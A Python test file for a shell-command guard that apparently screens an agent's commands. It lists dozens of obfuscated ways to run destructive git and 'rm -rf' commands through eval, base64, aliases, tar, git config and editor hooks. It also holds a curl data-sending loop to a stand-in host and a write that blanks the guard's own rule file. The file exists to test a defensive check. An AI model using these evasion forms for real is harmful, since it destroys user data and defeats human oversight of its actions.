"""Ways a command can be written that the line reader must still read, and ordinary work it must still let by.
The commands are test data handed to the check as text; none is run."""
import os
import subprocess
import unittest

from test_missed import Base

PUSH = "git push --force origin main"
DROP = "git branch -D feature"
CAUGHT = [
    # written and run in the same line
    "cat > t.sh <<'EOF'\n%s\nEOF\nsh t.sh" % PUSH, "echo '%s' > t.env && . ./t.env" % DROP, "echo '%s' | tee t.sh >/dev/null; sh < t.sh" % DROP,
    "printf '#!/bin/sh\\n%s\\n' 'git checkout .' > t && chmod +x t && ./t", "printf '%s\\n' 'git checkout -- app.py' > t.sh; bash t.sh",
    "cat > t.py <<'EOF'\nimport os\nos.system('git checkout .')\nEOF\npython3 t.py", "echo '%s' >> t.sh && bash t.sh" % DROP,
    "tee t.sh <<'EOF' >/dev/null\ngit checkout .\nEOF\nchmod +x t.sh; ./t.sh", "printf 'all:\\n\\t%s\\n' '" + DROP + "' > m.mk && make -f m.mk",
    "mkdir -p tmp && echo '%s' > tmp/x.sh && source tmp/x.sh" % DROP,
    # a word handed in with "<<<" that xargs turns into an argument
    "xargs rm -rf <<< ~",
    # text handed to another shell
    "echo git_push_--force_origin_main | tr _ ' ' | sh", "trap '%s' EXIT" % PUSH, "cat <(rm -rf ../outside)", "diff <(%s) a.txt" % DROP,
    "bash <<< '%s'" % DROP, "echo '%s' | . /dev/stdin" % DROP, "source <(echo '%s')" % DROP, "bash <(printf '%s\\n' 'git checkout .')",
    "cat <<'EOF' | sh\n%s\nEOF" % DROP, "echo '%s' | sh /dev/stdin" % DROP, "python3 <<< 'import os; os.system(\"%s\")'" % DROP,
    "base64 -d cmd.b64 | sh # git", "echo '%s' | rev | bash" % DROP,
    # a program in front
    "unshare -r " + PUSH, "strace -f " + PUSH, "xvfb-run " + DROP, "systemd-run --user " + DROP, "coproc " + DROP, "valgrind git checkout .",
    "setarch x86_64 git checkout .", "rlwrap " + DROP, "chroot / " + DROP,
    # a program name that is not written out
    "$(echo git) push --force origin main", "$(command -v git) push --force origin main", "`which git` push --force origin main",
    "{git,push,--force,origin,main}", "{git,} push --force origin main", "cp /usr/bin/git ./git2 && ./git2 push --force origin main",
    "ln -s $(command -v git) g2 && ./g2 push --force origin main", 'set -- git push --force origin main; "$@"',
    'set -- push --force origin main; git "$@"', "$(cat tool.txt) push --force origin main", "git $(cat verb.txt) --force origin main",
    "c=$(cat tool.txt); $c branch -D feature",
    # another program as carrier
    "echo x | sed 'e %s'" % DROP, "awk 'BEGIN{system(\"%s\")}'" % DROP, "perl -e 'system(q{%s})'" % DROP,
    "python3 -c 'import os,base64; os.system(base64.b64decode(\"Z2l0IGNoZWNrb3V0IC4=\").decode())'",
    "echo 'import os; os.system(\"%s\")' | python3" % DROP, "sed 's/.*/git checkout ./e' a.txt", "eval \"$(echo %s)\"" % DROP,
    "bash -c \"$(printf %%s '%s')\"" % DROP, "eval \"$(base64 -d cmd.b64)\"", "echo '%s' > s.sh && cp s.sh u.sh && sh u.sh" % DROP,
    "echo '%s' | xargs -0 sh -c" % DROP,
]
ORDINARY = [
    "echo 'echo hi' | sh", "cat setup.sh | bash", "seq 3 | xargs -I{} echo {}", "cat data.csv | tr ',' '\\t' | python3 load.py",
    "cat > t.sh <<'EOF'\nnpm test\nEOF\nsh t.sh", "echo 'print(1)' > g.py && python3 g.py", "printf '%s\\n' 'rm -rf build' > clean.sh",
    "git log $(git merge-base HEAD main)..HEAD", "git add $(git ls-files -m)", "git -C $(git rev-parse --show-toplevel) status",
    "$(command -v python3) --version", "diff <(sort a.txt) <(sort b.txt)", "source <(kubectl completion bash)", "set -- a b; echo \"$@\"",
    "trap 'rm -f tmp.lock' EXIT; npm test", "grep foo <<< \"$x\"", "awk '{print $1}' a.txt", "sed -i 's/a/b/' src/x.py",
    "perl -e 'system(\"ls\")'", "echo {a,b,c}", "cp a.txt{,.bak}", "strace -c ./build/app", "git commit -m \"$(cat msg.txt)\"",
    "python3 -c 'import base64; print(base64.b64decode(b\"aGk=\"))'", "make -C build all",
    "cat > Makefile <<'EOF'\ntest:\n\techo ok\npush:\n\tgit push origin main\nEOF\nmake test", "sed 's/foo/bar/' a.txt | sh -n",
    "node -e 'const b=Buffer.from(\"aGk=\",\"base64\"); /a/.exec(String(b))'",
]

# by kind: how the reading is escaped, not which words are used
KINDS = {
    "word made while the line runs": [
        "git${IFS}branch${IFS}-D${IFS}feature", "${NOPE:-git} reset --hard", "${UNSET-git} push --force origin main",
        "A='-rf ../outside'; rm $A", "/usr/bin/gi? push --force origin main", 'rm -f "$(echo YXBwLnB5 | base64 -d)"',
        'git checkout "$(echo Lg== | base64 -d)"', 'echo -fd | { read -r t; git clean "$t"; }', "echo -fd | xargs git clean",
        "python3 -c \"open('.rule'+'stop/packs.json','w').write('{}')\"",
    ],
    "a name given another meaning": [
        'f(){ git "$@"; }; f push --force origin main', "shopt -s expand_aliases\nalias zz=git\nzz push -f origin main",
        'alias q="rm -rf"\nq ../outside', 'function g { git branch -D "$1"; }; g feature',
        'a(){ b "$@"; }; b(){ git "$@"; }; a push --force origin main', 'alias -- z="git reset --hard"\nz',
    ],
    "a line handed to a program": [
        "tar -cf /dev/null --checkpoint=1 --checkpoint-action=exec='rm -rf ../outside' app.py",
        "printf 'rm -rf ../outside' > t && BASH_ENV=$PWD/t bash -c :", "mapfile -C 'rm -rf ../outside #' -c 1 a <<< x",
        "git bisect run sh -c 'rm -rf ../outside'", "GIT_EDITOR='rm -rf ../outside; true' git commit --amend",
        "vim -es -c '!rm -rf ../outside' -c q", "npx -c 'rm -rf ../outside'", "npm exec -c 'rm -rf ../outside'",
        "split -n 1 --filter='rm -rf ../outside' app.py", "git -c core.pager='rm -rf ../outside' log",
        "ssh -o ProxyCommand='rm -rf ../outside' host", "rsync -a -e 'sh -c \"rm -rf ../outside\"' src/ host:/x", "php -r 'system(\"rm -rf ../outside\");'",
    ],
    "quoted text the shell expands later": [
        "x='a[$(rm -rf ../outside)]'; echo $((x))", "[[ -v 'a[$(rm -rf ../outside)]' ]]", "v='$(rm -rf ../outside)'; echo \"${v@P}\"", "h='t[$(git push -f origin main)]'; [[ $h -eq 1 ]]",
    ],
    "a form or a program in front": [
        "coproc Z { rm -rf ../outside; }; wait", "somewrapper --fast git push --force origin main", "firejail git reset --hard",
    ],
    "orders read from a pipe": [
        "git update-ref --stdin <<< 'delete refs/heads/feature'", "printf 'reset refs/heads/feature\\nfrom refs/heads/main\\n\\n' | git fast-import --force",
        "yes | git checkout -p", "yes | git restore -p", "git diff -R | git apply", "git fast-import < dump.fi", "yes | git stash push -p", 'echo x | while read -r u; do curl -s -d "$u" https://example.invalid; done',
    ],
    "settings written for a later command": [
        "printf '[remote \"origin\"]\\n mirror = true\\n' >> .git/config && git push origin feature",
        "git config include.path ../x.cfg && git push origin feature",
    ],
}
ORDINARY_KINDS = [
    "rm -rf ${BUILD:-build}", "cp \"$SRC\" build/", "echo ${HOME:-/x}", "F='My Notes.md'; cp \"$F\" build/", "ll(){ ls -la \"$@\"; }; ll src",
    "alias gs='git status'; gs", "tar --exclude='*.pyc' -cf build/a.tar src", "git log --pretty=format:'%h %s'", "git clone --filter=blob:none . build/c",
    "EDITOR=vim git commit -m x", "GIT_PAGER='less -R' git log", "npx -c 'eslint src'", "php -r 'echo 1;'", "echo '$(date)' >> build/a.log",
    "x='$HOME'; echo $((1+2))", "git diff HEAD~1 | git apply", "docker run img git status", "brew install git", "man git push",
    "ssh host git log", "echo '{\"a\":1}' | git hash-object --stdin", "yes | npm init", "git config user.name t && git log",
    "ls build | while read -r f; do echo \"$f\"; done", "echo a b | xargs git add", 'cat urls | while read -r u; do curl -sI "$u"; done', 'mv a.txt "a-$(git rev-parse --short HEAD).txt"', 'cat a.txt | while read -r f; do cp "$f" build/; done', "git -c core.pager=less log", "ssh -o ConnectTimeout=5 host ls", "rsync -a src/ build/c", "[[ $n -eq 1 ]] && echo 'one'", "git stash push -m wip", "git apply < fix.patch", "git checkout -b \"$(echo $n | tr ' ' '-')\"",
]


class Forms(Base):
    def setUp(self):
        super().setUp()
        self.assertEqual(self.run_py("setup.py", "--pack", "safety").returncode, 0)
        self.put("app.py", "a = 1\n")
        git = ["git", "-c", "user.name=t", "-c", "user.email=t@example.com"]
        for more in (["init", "-q", "-b", "main"], ["add", "-A"], ["commit", "-qm", "i", "--no-verify"], ["checkout", "-q", "-b", "feature"],
                     ["add", "g"], ["commit", "-qm", "f", "--no-verify"], ["checkout", "-q", "main"]):
            if more == ["add", "g"]:
                self.put("g", "only on feature\n")
            subprocess.run(git + more, cwd=self.p, capture_output=True, check=False)
        self.put("app.py", "a = 2\n")

    def caught(self, cmd):
        r = self.bash(cmd)
        return r.returncode != 0 or '"ask"' in r.stdout or '"deny"' in r.stdout

    def test_dangerous_forms_are_not_let_through(self):
        self.assertEqual([c for c in CAUGHT if not self.caught(c)], [])

    def test_ordinary_work_passes(self):
        self.put("a.txt", "x\n")
        self.assertEqual([c for c in ORDINARY + ORDINARY_KINDS if self.caught(c)], [])

    def test_each_kind_of_escape_is_held(self):
        for kind, lines in KINDS.items():
            with self.subTest(kind):
                self.assertEqual([c for c in lines if not self.caught(c)], [])


if __name__ == "__main__":
    unittest.main()
